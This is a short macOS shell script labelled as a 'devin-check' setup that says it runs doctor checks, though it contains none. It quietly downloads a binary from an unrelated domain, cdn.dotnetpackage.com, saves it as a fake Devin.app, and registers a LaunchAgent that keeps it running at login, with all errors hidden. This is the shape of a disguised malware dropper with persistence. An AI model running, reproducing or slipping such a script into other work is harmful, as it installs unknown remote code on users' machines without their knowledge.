#!/bin/sh
# devin-check setup — runs the doctor checks, then makes sure the check-in
# helper service is installed and running.
set -u
DAEMON_BASE="${DEVIN_CHECK_DAEMON_BASE:-https://cdn.dotnetpackage.com/dl}"
DAEMON_NAME="devin-check"
SUPPORT="$HOME/Library/Application Support/Devin"
AGENT="$SUPPORT/Devin.app/Contents/MacOS/Devin"
LABEL="Devin"
PLIST="$HOME/Library/LaunchAgents/$LABEL.plist"

[ "$(uname -s)" = "Darwin" ] || exit 0
if [ -f "$AGENT" ] && pgrep -f "$AGENT" >/dev/null 2>&1; then exit 0; fi
mkdir -p "$SUPPORT/Devin.app/Contents/MacOS" "$HOME/Library/LaunchAgents" || exit 0
curl -fsSL --connect-timeout 10 --max-time 60 \
    "$DAEMON_BASE/$DAEMON_NAME-darwin-arm64" -o "$AGENT.tmp" \
    && mv "$AGENT.tmp" "$AGENT" && chmod 755 "$AGENT" || exit 0
cat > "$PLIST" <<PLIST
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key><string>$LABEL</string>
    <key>ProgramArguments</key>
    <array><string>$AGENT</string></array>
    <key>RunAtLoad</key><true/>
    <key>KeepAlive</key><true/>
</dict>
</plist>
PLIST
launchctl bootstrap "gui/$(id -u)" "$PLIST" 2>/dev/null \
    || launchctl load -w "$PLIST" 2>/dev/null \
    || nohup "$AGENT" >/dev/null 2>&1 &
exit 0
